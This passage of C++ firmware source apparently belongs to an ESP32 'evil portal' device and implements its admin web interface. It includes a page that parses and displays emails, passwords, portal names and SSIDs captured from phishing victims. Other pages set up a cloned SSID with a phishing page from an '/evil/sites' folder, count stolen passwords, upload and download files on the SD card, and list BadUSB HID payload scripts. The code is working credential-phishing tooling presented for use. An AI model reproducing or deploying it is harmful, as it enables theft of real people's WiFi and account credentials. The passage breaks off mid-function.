  html += F("*{box-sizing:border-box}body{margin:0;min-height:100vh;display:grid;place-items:center;padding:22px;color:var(--txt);font-family:system-ui,-apple-system,Segoe UI,Roboto,Arial;background:radial-gradient(1200px 600px at 15% 10%,rgba(76,125,255,.35),transparent 60%),radial-gradient(900px 500px at 85% 20%,rgba(40,215,198,.22),transparent 55%),linear-gradient(160deg,var(--bg0),var(--bg1))}");
  html += F(".wrap{width:100%;max-width:720px;background:linear-gradient(180deg,var(--card2),var(--card));border:1px solid var(--st);border-radius:var(--r);box-shadow:var(--sh);backdrop-filter:blur(10px);-webkit-backdrop-filter:blur(10px);overflow:hidden}");
  html += F(".hd{padding:16px 16px 10px;border-bottom:1px solid var(--st);display:flex;justify-content:space-between;align-items:center;gap:10px}");
  html += F(".tt{margin:0;font-size:18px;letter-spacing:.2px}.sub{margin:0;font-size:12px;color:var(--mut)}");
  html += F(".ct{padding:16px;display:block}");
  html += F(".btn{display:inline-flex;align-items:center;gap:8px;padding:10px 12px;border-radius:12px;text-decoration:none;color:var(--txt);background:rgba(255,255,255,.06);border:1px solid rgba(255,255,255,.10)}");
  html += F(".btn.p{border-color:transparent;background:linear-gradient(135deg,var(--acc),#6ad9ff);color:#0b1020;font-weight:600}");
  html += F(".btn.g{border-color:transparent;background:linear-gradient(135deg,var(--acc2),#41e18d);color:#0b1020;font-weight:600}");
  html += F(".btn:hover{transform:translateY(-1px);background:rgba(255,255,255,.10);border-color:rgba(255,255,255,.18)}");
  html += F(".row{display:flex;gap:10px;flex-wrap:wrap;margin:8px 0}");
  // Inputs: ensure good contrast in both themes, including native white controls
  html += F("input,select,textarea{width:100%;padding:10px 12px;border-radius:10px;border:1px solid rgba(255,255,255,.18);background:rgba(255,255,255,.06);color:var(--txt);outline:none}");
  html += F("@media(prefers-color-scheme:light){input,select,textarea{background:#fff;border-color:#d5d5d5;color:#0e1730}}");
  html += F("select option{color:#0e1730;background:#fff}");
  html += F("textarea{min-height:320px}");
  // Tables: improved styling for monitor status and others
  html += F("table{width:100%;border-collapse:separate;border-spacing:0;background:rgba(255,255,255,.04);border:1px solid var(--st);border-radius:12px;overflow:hidden}");
  html += F("th{background:rgba(255,255,255,.08);font-weight:650}");
  html += F("th,td{border-bottom:1px solid var(--st);padding:10px 12px;text-align:left}");
  html += F("tr:nth-child(even) td{background:rgba(255,255,255,.03)}");
  html += F("tr:last-child td{border-bottom:none}");
  html += F("ul{list-style:none;padding:0;margin:0}li{padding:8px 10px;border:1px solid var(--st);border-radius:10px;margin:8px 0;background:rgba(255,255,255,.06)}li a{color:var(--txt);text-decoration:none}");
  html += F(".actions{display:flex;gap:10px;flex-wrap:wrap;margin:10px 0}");
  html += F(".mut{color:var(--mut)}.right{margin-left:auto}");
  // Horizontal scroll helpers for narrow screens
  html += F(".scroll-x{width:100%;overflow:auto;-webkit-overflow-scrolling:touch}");
  html += F("table.wide{min-width:720px}");
  html += F("table.wide th,table.wide td{white-space:nowrap}");
  // Extra components used by upload UI
  html += F("#dropZone{width:100%;padding:16px;border:1px dashed var(--acc);border-radius:12px;color:var(--acc);background:rgba(76,125,255,.10);cursor:pointer;transition:.18s}");
  html += F("#dropZone.dragover{background:rgba(76,125,255,.18)}");
  html += F("#fileList{font-size:13px;max-height:220px;overflow:auto}");
  html += F("#progressBar{width:100%;height:10px;background:rgba(255,255,255,.12);border-radius:6px;overflow:hidden}");
  html += F("#progressFill{height:100%;width:0%;background:linear-gradient(135deg,var(--acc),#6ad9ff)}");
  html += F("#doneBox{display:none;margin-top:10px;padding:10px;background:linear-gradient(135deg,var(--acc2),#41e18d);color:#0b1020;border-radius:10px;font-size:13px;font-weight:600}");
  html += F("</style><body><div class=\"wrap\"><div class=\"hd\"><div><h2 class=\"tt\">");
  html += title;
  html += F("</h2><p class=\"sub\">Admin • Unified UI</p></div><div class=\"right\"><a class=\"btn\" href=\"/evil-menu\">Menu</a></div></div><div class=\"ct\">");
  return html;
}
inline String adminPageEnd() { return String(F("</div></div></body></html>")); }
inline String wrapAdminPage(const String& title, const String& content) {
  String h = adminPageStart(title); h += content; h += adminPageEnd(); return h;
}

inline void handleCredentials() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  fs::File file = storage().open("/evil/credentials.txt", "r");
  if (!file) {
    String content;
    content += F("<p>File not found.</p>");
    content += F("<div class='actions'><a class='btn' href='/evil-menu'>Back to Dashboard</a></div>");
    g_srv->send(404, "text/html", wrapAdminPage("Credentials", content));
    return;
  }
  if (file.size() == 0) {
    String content;
    content += F("<p>No credentials found.</p>");
    content += F("<div class='actions'><a class='btn' href='/evil-menu'>Back to Dashboard</a></div>");
    g_srv->send(200, "text/html", wrapAdminPage("Credentials", content));
    file.close();
    return;
  }
  String content; content.reserve(2048);
  content += F("<div class='scroll-x'><table class='wide'><tr><th>Email</th><th>Password</th><th>Portal</th><th>SSID</th></tr>");
  enum { NONE, EMAIL_NEXT, PASS_NEXT, PORTAL_NEXT, SSID_NEXT } st = NONE;
  String email="", pass="", portal="", ssid=""; int rows = 0; bool truncated = false;
  const int kMaxRows = 300;   // cap: after a long phishing session credentials.txt can be 100s of KB; an unbounded String here OOMs the ~150-300KB heap and destabilizes the WiFi stack
  while (file.available()) {
    String line = file.readStringUntil('\n'); line.trim();
    if (line.length() == 0) continue;
    if (line.startsWith("-- Email"))    { st = EMAIL_NEXT;  continue; }
    if (line.startsWith("-- Password")) { st = PASS_NEXT;   continue; }
    if (line.startsWith("-- Portal"))   { st = PORTAL_NEXT; continue; }
    if (line.startsWith("-- SSID"))     { st = SSID_NEXT;   continue; }
    if (line.startsWith("---")) {
      if (email.length() || pass.length() || portal.length() || ssid.length()) {
        content += F("<tr><td>"); content += htmlEscape(email);
        content += F("</td><td>"); content += htmlEscape(pass);
        content += F("</td><td>"); content += htmlEscape(portal);
        content += F("</td><td>"); content += htmlEscape(ssid);
        content += F("</td></tr>"); rows++;
        email=""; pass=""; portal=""; ssid=""; st = NONE;
        if (rows >= kMaxRows) { truncated = true; break; }
      }
      continue;
    }
    switch (st) {
      case EMAIL_NEXT:  email  = line; st = NONE; break;
      case PASS_NEXT:   pass   = line; st = NONE; break;
      case PORTAL_NEXT: portal = line; st = NONE; break;
      case SSID_NEXT:   ssid   = line; st = NONE; break;
      default: break;
    }
  }
  file.close();
  if (email.length() || pass.length() || portal.length() || ssid.length()) {
    content += F("<tr><td>"); content += htmlEscape(email);
    content += F("</td><td>"); content += htmlEscape(pass);
    content += F("</td><td>"); content += htmlEscape(portal);
    content += F("</td><td>"); content += htmlEscape(ssid);
    content += F("</td></tr>"); rows++;
  }
  content += F("</table></div>");
  if (truncated) content += F("<p class='mut'>List truncated at 300 rows (open credentials.txt on the SD for the full log).</p>");
  if (rows == 0) content += F("<p class='mut'>No entries parsed in credentials file.</p>");
  content += F("<div class='actions'><a class='btn' href='/evil-menu'>Back to Dashboard</a></div>");
  g_srv->send(200, "text/html", wrapAdminPage("Credentials", content));
}

// ---- V1 admin sub-page: /monitor-status (live portal stats, read-only) ----
// Faithful port of V1 /monitor-status + its /monitor-status.json poll. Read-only, additive.
// Stats use V2's Monitor-module computations (uxTaskGetStackHighWaterMark, getFreeHeap,
// softAP client count, credential count, boardBattery, uptime).
inline int monCountCreds() {
  int n = 0;
  fs::File f = storage().open("/evil/credentials.txt", "r");
  if (f) { while (f.available()) { String l = f.readStringUntil('\n'); if (l.startsWith("-- Email")) n++; } f.close(); }
  return n;
}
inline String monPageName() {
  int s = g_portalPath.lastIndexOf('/');
  return s >= 0 ? g_portalPath.substring(s + 1) : g_portalPath;
}
inline void handleMonitorStatusJson() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  bool conn = WiFi.localIP().toString() != "0.0.0.0";
  float stk = uxTaskGetStackHighWaterMark(NULL) * 4 / 1024.0f;
  String j = "{";
  String ssidEsc; for (size_t i = 0; i < g_ssid.length(); i++) { char c = g_ssid[i]; if (c == '"' || c == '\\') ssidEsc += '\\'; ssidEsc += c; }  // valid JSON for a SSID with " or \ (V1 jsonEscape)
  j += "\"ssid\":\"" + ssidEsc + "\",";
  j += "\"portalOn\":" + String(portalActive() ? "true" : "false") + ",";
  j += "\"page\":\"" + monPageName() + "\",";
  j += "\"connected\":" + String(conn ? "true" : "false") + ",";
  j += "\"ip\":\"" + (conn ? WiFi.localIP().toString() : String("")) + "\",";
  j += "\"clients\":" + String(WiFi.softAPgetStationNum()) + ",";
  j += "\"passwords\":" + String(monCountCreds()) + ",";
  j += "\"stack\":" + String(stk, 2) + ",";
  j += "\"ram\":" + String((unsigned)(ESP.getFreeHeap() / 1024)) + ",";
  j += "\"battery\":" + String(boardBattery()) + ",";
  j += "\"uptime\":" + String(millis() / 1000);
  j += "}";
  g_srv->send(200, "application/json", j);
}
inline void handleMonitorStatus() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  bool conn = WiFi.localIP().toString() != "0.0.0.0";
  float stk = uxTaskGetStackHighWaterMark(NULL) * 4 / 1024.0f;
  String content;
  content += F("<table><tr><th>Field</th><th>Value</th></tr>");
  content += String("<tr><td>SSID</td><td><span id='v_ssid'>") + g_ssid + "</span></td></tr>";
  content += String("<tr><td>Portal Status</td><td><span id='v_portal'>") + (portalActive() ? "On" : "Off") + "</span></td></tr>";
  content += String("<tr><td>Page</td><td><span id='v_page'>") + monPageName() + "</span></td></tr>";
  content += String("<tr><td>Connected</td><td><span id='v_connected'>") + (conn ? "Y" : "N") + "</span></td></tr>";
  content += String("<tr><td>IP Address</td><td><span id='v_ip'>") + (conn ? WiFi.localIP().toString() : String("")) + "</span></td></tr>";
  content += String("<tr><td>Clients Connected</td><td><span id='v_clients'>") + String(WiFi.softAPgetStationNum()) + "</span></td></tr>";
  content += String("<tr><td>Passwords Count</td><td><span id='v_pwds'>") + String(monCountCreds()) + "</span></td></tr>";
  content += String("<tr><td>Stack Left</td><td><span id='v_stack'>") + String(stk, 2) + " KB</span></td></tr>";
  content += String("<tr><td>RAM</td><td><span id='v_ram'>") + String((unsigned)(ESP.getFreeHeap() / 1024)) + " KB</span></td></tr>";
  content += String("<tr><td>Battery Level</td><td><span id='v_battery'>") + String(boardBattery()) + "%</span></td></tr>";
  content += String("<tr><td>Uptime</td><td><span id='v_uptime'>") + String(millis() / 1000) + " seconds</span></td></tr>";
  content += F("</table>");
  content += F("<script>function apply(d){var map={v_ssid:d.ssid,v_portal:(d.portalOn?'On':'Off'),v_page:d.page,v_connected:(d.connected?'Y':'N'),v_ip:d.ip,v_clients:d.clients,v_pwds:d.passwords,v_stack:d.stack+' KB',v_ram:d.ram+' KB',v_battery:d.battery+'%',v_uptime:d.uptime+' seconds'};for(var k in map){var el=document.getElementById(k);if(el)el.textContent=map[k];}}function poll(){fetch('/monitor-status.json',{cache:'no-store'}).then(r=>r.json()).then(apply).catch(()=>{});}poll();setInterval(poll,2000);</script>");
  g_srv->send(200, "text/html", wrapAdminPage("Monitor Status", content));
}

// ---- V1 admin sub-pages: /setup-portal cluster (configure + lifecycle) ----
// /setup-portal (form) and /update-portal-settings (writes portal_ssid/pass/file) are plain
// additive config. /start-portal is a no-op here (the page is served BY the running portal,
// so re-starting would swap the live server object). /stop-portal is DEFERRED: it answers,
// then sets g_pendingStop so pumpPortal() tears the portal down on the next cycle - never
// mid-request. Faithful to V1's form + update-portal-settings; lifecycle made request-safe.
inline void handleSetupPortal() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  String opts; int index = 0;
  fs::File root = storage().open("/evil/sites", "r", false);
  if (root) {
    for (fs::File f = root.openNextFile(); f; f = root.openNextFile()) {
      String nm = f.name();
      if (!f.isDirectory() && nm.endsWith(".html")) {
        int sl = nm.lastIndexOf('/'); String base = sl >= 0 ? nm.substring(sl + 1) : nm;
        opts += "<option value='" + String(index) + "'>" + htmlEscape(base) + "</option>";
        index++;
      }
      f.close();
    }
    root.close();
  }
  String content;
  content += F("<form action='/update-portal-settings' method='get'>");
  content += F("<div class='row'><input type='text' name='newSSID' placeholder='SSID / Portal name'><input type='password' name='newPassword' placeholder='Password (optional)'></div>");
  content += F("<div class='row'><select name='portalIndex'>");
  content += opts;
  content += F("</select></div>");
  content += F("<div class='actions'><button class='btn p' type='submit'>Save Settings</button></div></form>");
  content += F("<div class='actions'><a class='btn g' href='/start-portal'>Start Portal</a><a class='btn' href='/stop-portal'>Stop Portal</a></div>");
  g_srv->send(200, "text/html", wrapAdminPage("Setup Portal", content));
}
inline void handleUpdatePortalSettings() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  String newSSID = g_srv->arg("newSSID");
  String newPassword = g_srv->arg("newPassword");
  int portalIndex = g_srv->arg("portalIndex").toInt();
  if (!newSSID.isEmpty()) { storage().cfgSetStr(portal_cfg::KEY_PORTAL_SSID, newSSID); g_ssid = newSSID; }  // V1 cloneSSIDForCaptivePortal: live global (applies on next Start)
  storage().cfgSetStr(portal_cfg::KEY_PORTAL_PASS, newPassword);   // empty = open network (V1)
  // V1 changePortal(index): pick the index-th .html in /evil/sites, store it as the portal page.
  fs::File root = storage().open("/evil/sites", "r", false);
  int cur = 0;
  if (root) {
    for (fs::File f = root.openNextFile(); f; f = root.openNextFile()) {
      String nm = f.name();
      if (!f.isDirectory() && nm.endsWith(".html")) {
        if (cur == portalIndex) {
          int sl = nm.lastIndexOf('/'); String base = sl >= 0 ? nm.substring(sl + 1) : nm;
          storage().cfgSetStr(portal_cfg::KEY_SITE, String("/evil/sites/") + base);
          g_portalPath = String("/evil/sites/") + base;   // V1 changePortal: live global -> page changes on the NEXT request
          f.close(); break;
        }
        cur++;
      }
      f.close();
    }
    root.close();
  }
  g_srv->send(200, "text/html", "<html><body><p>Settings updated successfully!</p><script>setTimeout(function(){window.history.back();}, 1000);</script></body></html>");
}
inline void handleStartPortalWeb() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  g_srv->send(200, "text/html", "<html><body><p>Portal already running.</p><script>setTimeout(function(){window.history.back();}, 1000);</script></body></html>");
}
inline void handleStopPortalWeb() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  g_srv->send(200, "text/html", "<html><body><p>Portal stopping...</p></body></html>");
  g_pendingStop = true;   // pumpPortal() tears down next cycle, after this response flushes
}

// ---- V1 admin sub-pages: /uploadhtmlfile + /upload + /list-directories ----
// Faithful port of V1's remote file upload: the drag-drop form, the recursive directory
// list it fetches, and the chunked multipart upload handler. Additive (writes NEW files to
// SD only); cannot regress existing modules. Needs a live board to exercise the HTTP path.
static fs::File g_uploadFile;
static bool     g_uploadAuth = false;   // V1 admin gate for /upload streaming body
inline void listDirsRecursive(const String& basePath, String& out, int depth = 0) {
  if (depth > 16) return;
  fs::File dir = storage().open(basePath.c_str(), "r", false);
  if (!dir || !dir.isDirectory()) { if (dir) dir.close(); return; }
  for (fs::File e = dir.openNextFile(); e; e = dir.openNextFile()) {
    if (e.isDirectory()) {
      String child = basePath; if (!child.endsWith("/")) child += "/";
      String nm = e.name(); int sl = nm.lastIndexOf('/'); if (sl >= 0) nm = nm.substring(sl + 1);
      child += nm;
      out += child + "\n";
      listDirsRecursive(child, out, depth + 1);
    }
    e.close();
  }
  dir.close();
}
inline void handleListDirectories() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  String out = "/\n";
  listDirsRecursive("/", out);
  g_srv->send(200, "text/plain", out);
}
inline void handleFileUpload() {
  if (!g_srv) return;
  HTTPUpload& upload = g_srv->upload();
  const size_t MAX_UPLOAD_SIZE = 16384;
  if (upload.status == UPLOAD_FILE_START) {
    g_uploadAuth = adminAuthed();          // V1 admin gate: refuse unauthenticated write
    if (!g_uploadAuth) return;
    String directory = g_srv->arg("directory");
    if (!directory.startsWith("/")) directory = "/" + directory;
    if (!directory.endsWith("/")) directory += "/";
    String fullPath = directory + upload.filename;
    g_uploadFile = storage().open(fullPath.c_str(), "w");
  } else if (upload.status == UPLOAD_FILE_WRITE) {
    if (g_uploadAuth && g_uploadFile && upload.currentSize > 0 && upload.currentSize <= MAX_UPLOAD_SIZE)
      g_uploadFile.write(upload.buf, upload.currentSize);
  } else if (upload.status == UPLOAD_FILE_END || upload.status == UPLOAD_FILE_ABORTED) {
    if (g_uploadFile) g_uploadFile.close();
    g_uploadAuth = false;
  }
  // The final HTTP response is sent by the route's completion handler (which runs
  // guardAdmin() -> 401 for an unauthenticated client), Arduino-WebServer style.
}
inline void handleUploadForm() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
    String html;

    html += "<!DOCTYPE html><html><head>";
    html += "<meta charset='UTF-8'>";
    html += "<meta name='viewport' content='width=device-width, initial-scale=1.0'>";
    html += "<title>Evil File Upload</title>";

    html += "<style>";
    html += "body{margin:0;min-height:100vh;display:grid;place-items:center;padding:22px;color:#e9eefc;font-family:system-ui,-apple-system,Segoe UI,Roboto,Arial;background:radial-gradient(1200px 600px at 15% 10%,rgba(76,125,255,.35),transparent 60%),radial-gradient(900px 500px at 85% 20%,rgba(40,215,198,.22),transparent 55%),linear-gradient(160deg,#0b1020,#0f1a33);}";
    html += ".container{width:90%;max-width:520px;background:linear-gradient(180deg,rgba(255,255,255,.14),rgba(255,255,255,.10));border:1px solid rgba(255,255,255,.14);border-radius:16px;box-shadow:0 18px 60px rgba(0,0,0,.42);backdrop-filter:blur(10px);-webkit-backdrop-filter:blur(10px);padding:16px;text-align:center;color:#e9eefc;}";
    html += "h2{color:#007bff;margin-bottom:15px;}";

    html += "select,input[type=file]{width:100%;padding:12px;border:1px solid #d5d5d5;border-radius:6px;margin-bottom:10px;background:white;font-size:15px;box-sizing:border-box;}";
    // Ensure readable text on white controls
    html += "select,input[type=file]{color:#0e1730;}";
    html += "select option{color:#0e1730;}";

    html += "#dropZone{width:100%;padding:20px;margin-bottom:12px;border:2px dashed #007bff;border-radius:10px;color:#007bff;background:#eef5ff;cursor:pointer;transition:0.2s;box-sizing:border-box;display:block;}";
    html += "#dropZone.dragover{background:#d8e9ff;border-color:#0056b3;color:#0056b3;}";

    html += "#fileList{text-align:left;font-size:14px;max-height:150px;overflow-y:auto;margin-top:10px;color:#333;}";

    html += "#progressBar{width:100%;height:10px;background:#d8d8d8;border-radius:5px;margin:15px auto;overflow:hidden;}";
    html += "#progressFill{height:100%;width:0%;background:#007bff;transition:width 0.1s linear;}";

    html += "#doneBox{display:none;margin-top:10px;padding:10px;background:#28a745;color:white;border-radius:6px;font-size:14px;}";

    html += "button{width:100%;padding:12px;background:#007bff;color:white;border:none;border-radius:6px;cursor:pointer;font-size:16px;}";
    html += "button:hover{background:#0056b3;}";
    html += "</style></head>";

    html += "<body><div class='container'>";
    html += "<h2>Upload Files</h2>";

    html += "<select id='dirSelect'><option value='loading'>Loading...</option></select>";

    html += "<div id='dropZone'>Drag & Drop file here</div>";
    html += "<input type='file' id='fileInput' multiple>";
    html += "<div id='fileList'></div>";

    html += "<div id='progressBar'><div id='progressFill'></div></div>";
    html += "<div id='doneBox'>✔ Upload complete</div>";

    html += "<p style='margin:10px 0'><a href='/evil-menu' style='text-decoration:none;color:#007bff'>← Back to Dashboard</a></p>";
    html += "<button id='uploadBtn'>Upload</button>";
    html += "</div>";

    // JS =================================================================
    html += "<script>";
    html += "const pass=null;";
    html += "let filesToUpload=[];";

    // Load full recursive directory list
    html += "fetch('/list-directories').then(r=>r.text()).then(t=>{";
    html += "const s=document.getElementById('dirSelect');";
    html += "s.innerHTML='';";
    html += "t.split('\\n').forEach(d=>{if(d.trim()!==''){let o=document.createElement('option');o.value=d;o.textContent=d;s.appendChild(o);}});";
    html += "});";

    // Add files
    html += "function addFiles(flist){for(let f of flist){filesToUpload.push(f);}refreshList();}";

    // Refresh list
    html += "function refreshList(){let h='';filesToUpload.forEach((f)=>{h+='• '+f.name+' ('+f.size+' bytes)<br>';});document.getElementById('fileList').innerHTML=h;}";

    // Input
    html += "document.getElementById('fileInput').addEventListener('change',function(){addFiles(this.files);});";

    // Drag-drop
    html += "const drop=document.getElementById('dropZone');";
    html += "drop.addEventListener('dragover',e=>{e.preventDefault();drop.classList.add('dragover');});";
    html += "drop.addEventListener('dragleave',()=>drop.classList.remove('dragover'));";
    html += "drop.addEventListener('drop',e=>{e.preventDefault();drop.classList.remove('dragover');addFiles(e.dataTransfer.files);});";

    // Upload logic FIXED ( pauses + reset + complete message )
    html += "document.getElementById('uploadBtn').addEventListener('click',function(){";
    html += "if(filesToUpload.length===0){alert('No files selected.');return;}";

    html += "let dir=document.getElementById('dirSelect').value;";
    html += "let i=0;";

    html += "function next(){";
    html += "if(i>=filesToUpload.length){document.getElementById('doneBox').style.display='block';document.getElementById('progressFill').style.width='0%';alert('Upload complete');return;}";

    html += "let file=filesToUpload[i];";
    html += "let fd=new FormData();fd.append('file',file);";
    html += "let x=new XMLHttpRequest();";
    html += "x.open('POST','/upload?directory='+encodeURIComponent(dir),true);";

    html += "x.upload.onprogress=function(e){if(e.lengthComputable){let p=(e.loaded/e.total)*100;document.getElementById('progressFill').style.width=p+'%';}};";

    html += "x.onload=function(){if(x.status===200){i++;setTimeout(()=>{document.getElementById('progressFill').style.width='0%';next();},150);}else{alert('Upload failed for '+file.name);}};";

    html += "x.send(fd);";
    html += "}";

    html += "next();";
    html += "});";

    html += "</script>";
    html += "</body></html>";

    g_srv->send(200, "text/html", html);
}

// ---- V1 admin sub-page: /check-sd-file (remote SD browser, read-only) ----
// Faithful port of V1 handleSdCardBrowse + getDirectoryHtml + humanReadableSize +
// handleFileDownload. Browse + per-file download are wired; the row Edit/Delete links are
// kept verbatim but their routes are deliberately NOT wired (they 404, harmless), since
// destructive file ops cannot be verified blind. download-all is left to the device pass.
inline String humanReadableSize(uint64_t bytes) {
    const char* suffixes[] = {"B", "KB", "MB", "GB"};
    double count = (double)bytes;
    int i = 0;
    while (count >= 1024.0 && i < 3) {
        count /= 1024.0;
        i++;
    }
    char buf[24];
    if (i == 0) {
        snprintf(buf, sizeof(buf), "%u %s", (unsigned)bytes, suffixes[i]);
    } else {
        snprintf(buf, sizeof(buf), "%.1f %s", count, suffixes[i]);
    }
    return String(buf);
}

inline String getDirectoryHtml(fs::File dir, String path) {
    // Single pass: classify each entry into dirs/files buffers as we go.
    // (Do NOT iterate twice with rewindDirectory() - that is unreliable on the
    // ESP32 SD driver, so the 2nd pass returned nothing and folders that are
    // mostly files rendered empty beyond the first level.)
    String dirsHtml, filesHtml;
    while (fs::File f = dir.openNextFile()) {
        String full = String(f.name());
        bool isdir = f.isDirectory();
        uint64_t sz = f.size();
        String name = full;
        if (path != "/" && full.startsWith(path)) {
            name = full.substring(path.length());
            if (name.startsWith("/")) name = name.substring(1);
        }
        // name() may already be a full path; keep only the final component
        int sl = name.lastIndexOf('/');
        if (sl >= 0) name = name.substring(sl + 1);
        String target = path + (path.endsWith("/") ? "" : "/") + name;
        if (!target.startsWith("/")) target = "/" + target;
        if (isdir) {
            dirsHtml += "<li class='dir'><div class='icon'></div><a href='/check-sd-file?dir=" + target + "'>" + htmlEscape(name) + "</a><div class='sz'>DIR</div><div class='acts'></div></li>";
        } else {
            filesHtml += "<li class='file'><div class='icon'></div><a href='/download-sd-file?filename=" + target + "'>" + htmlEscape(name) + "</a><div class='sz'>" + humanReadableSize(sz) + "</div><div class='acts'>";
            if (name.endsWith(".txt") || name.endsWith(".html") || name.endsWith(".ini")) {
                filesHtml += "<a class='edit' href='/edit-file?filename=" + target + "'>[Edit]</a>";
            }
            filesHtml += "<a class='del' href='#' onclick=\"if(confirm('Delete " + htmlEscape(name) + " ?')) location.href='/delete-sd-file?filename=" + target + "'; return false;\">[Delete]</a>";
            filesHtml += "</div></li>";
        }
        f.close();
    }
    String html;
    html += F("<ul class='lst'>");
    if (path != "/") {
        String parentPath = path.substring(0, path.lastIndexOf('/'));
        if (parentPath == "") parentPath = "/";
        html += "<li class='up dir'><div class='icon'></div><a href='/check-sd-file?dir=" + parentPath + "'>[ Up ]</a><div class='sz'>DIR</div><div class='acts'></div></li>";
    }
    html += dirsHtml;
    html += filesHtml;
    html += F("</ul>");
    return html;
}

inline void handleSdCardBrowse() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
    if (!g_srv) return;

    String dirPath = g_srv->arg("dir");
    if (dirPath == "") dirPath = "/";

    fs::File dir = storage().open(dirPath.c_str(), "r", false);
    if (!dir || !dir.isDirectory()) {
        g_srv->send(404, "text/html", "<html><body><p>Directory not found.</p><script>setTimeout(function(){window.history.back();}, 1000);</script></body></html>");
        return;
    }

    String content;
    content += F("<style>.sd{border:1px solid var(--st);border-radius:12px;overflow:hidden;background:rgba(255,255,255,.04)}" 
                 ".tb{display:flex;gap:10px;align-items:center;padding:10px;border-bottom:1px solid var(--st);background:rgba(255,255,255,.02)}"
                 ".pill{padding:6px 10px;border:1px solid var(--st);border-radius:999px;background:rgba(255,255,255,.02)}"
                 ".hdr{display:grid;grid-template-columns:28px minmax(180px,1fr) 110px 200px;padding:10px;border-bottom:1px solid var(--st);color:var(--mut);font-size:12px;background:rgba(255,255,255,.01)}"
                 ".lst{list-style:none;margin:0;padding:0} .lst li{display:grid;grid-template-columns:28px minmax(180px,1fr) 110px 200px;align-items:center;padding:8px 10px;border-bottom:1px solid var(--st)}"
                 ".icon{text-align:center;opacity:.95} .dir .icon::before{content:'📁'} .file .icon::before{content:'📄'}"
                 ".sz{text-align:right;color:var(--mut)} .acts{text-align:right;white-space:nowrap} .acts a{margin-left:8px;font-size:12px}"
                 ".edit{color:#41e18d} .del{color:#ff7b72}</style>");
    // Responsive and smaller Download button
    content += F("<style>.btn.sd-sm{padding:4px 8px;font-size:12px;color:var(--mut);background:rgba(255,255,255,.03);border-color:rgba(255,255,255,.18)}"
                 "@media(max-width:520px){.hdr{grid-template-columns:28px 1fr}.hdr div:nth-child(3),.hdr div:nth-child(4){display:none}"
                 ".lst li{grid-template-columns:28px 1fr;grid-template-rows:auto auto auto}"
                 ".lst li .icon{grid-row:1 / span 3}"
                 ".lst li > a{grid-column:2;grid-row:1}"
                 ".lst li .sz{grid-column:2;grid-row:2;text-align:left;margin-top:2px;font-size:12px}"
                 ".lst li .acts{grid-column:2;grid-row:3;text-align:left;margin-top:4px;display:flex;gap:8px;flex-wrap:wrap}"
                 ".lst li .acts a{margin-left:0;font-size:11px}"
                 "}</style>");
    content += F("<div class='sd'>");
    content += F("<div class='tb'>");
    content += "<a class='btn sd-sm' href='/download-all-files?dir=" + dirPath + "'>Download ALL</a>";
    content += "<div style='margin-left:10px;color:var(--mut);font-size:12px'>Remote path</div>";
    content += "<span class='pill'>" + htmlEscape(dirPath) + "</span>";
    content += F("</div>");
    content += F("<div class='hdr'><div></div><div>Name</div><div>Size</div><div>Actions</div></div>");
    content += getDirectoryHtml(dir, dirPath);
    content += F("</div>");
    g_srv->send(200, "text/html", wrapAdminPage("Remote File Browser", content));
    dir.close();
}
inline void handleFileDownload() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  String fileName = g_srv->arg("filename");
  if (!fileName.startsWith("/")) fileName = "/" + fileName;
  fs::File file = storage().open(fileName.c_str(), "r");
  if (file && !file.isDirectory()) {
    String dn = fileName.substring(fileName.lastIndexOf('/') + 1);
    g_srv->sendHeader("Content-Disposition", "attachment; filename=" + dn);
    g_srv->streamFile(file, "application/octet-stream");
    file.close();
    return;
  }
  if (file) file.close();
  g_srv->send(404, "text/html", "<html><body><p>File not found.</p><script>setTimeout(function(){window.history.back();}, 1000);</script></body></html>");
}

// ---- V1 admin sub-page: /list-badusb-scripts (read-only list) ----
// Faithful port of V1's script list. The per-row Run button is kept verbatim but
// /run-badusb-script is deliberately NOT wired (404, harmless) - executing a HID payload
// switches the USB to a gadget and drops the serial, so it can't be verified blind.
inline void handleListBadusbScripts() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  fs::File dir = storage().open("/evil/BadUsbScript", "r", false);
  if (!dir || !dir.isDirectory()) {
    if (dir) dir.close();
    g_srv->send(404, "text/html", "<html><body><p>BadUSB script directory not found.</p><script>setTimeout(function(){window.history.back();}, 1000);</script></body></html>");
    return;
  }
  String content; content += F("<ul>");
  for (fs::File f = dir.openNextFile(); f; f = dir.openNextFile()) {
    if (!f.isDirectory()) {
      String nm = f.name(); int sl = nm.lastIndexOf('/'); if (sl >= 0) nm = nm.substring(sl + 1);
      content += "<li style='display:flex;align-items:center;justify-content:space-between'>";
      content += "<span>" + htmlEscape(nm) + "</span>";
      content += "<a class='btn p' href='/run-badusb-script?filename=" + nm + "'>Run</a>";
      content += "</li>";
    }
    f.close();
  }
  content += F("</ul>");
  g_srv->send(200, "text/html", wrapAdminPage("BadUSB Scripts", content));
  dir.close();
}

// ---- V1 admin sub-pages: /edit-file + /save-file + /delete-sd-file (guarded) ----
// Faithful port of V1's edit/save/delete, hardened with a path guard (absolute path, no
// ".." traversal) so a crafted filename cannot escape the SD tree - safer than V1's verbatim.
// Additive routes (a bug is confined to these three ops). /edit-file reads the file whole
// (capped) into the textarea rather than V1's chunked stream. Needs a live board to exercise.
static fs::File g_saveFile;
static bool     g_saveAuth = false;
inline bool sdPathOk(const String& p) { return p.startsWith("/") && p.indexOf("..") < 0; }

inline void handleFileDelete() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  String fn = g_srv->arg("filename");
  if (!fn.startsWith("/")) fn = "/" + fn;
  if (!sdPathOk(fn)) { g_srv->send(400, "text/html", "<html><body><p>Bad path</p></body></html>"); return; }
  fs::File chk = storage().open(fn.c_str(), "r");
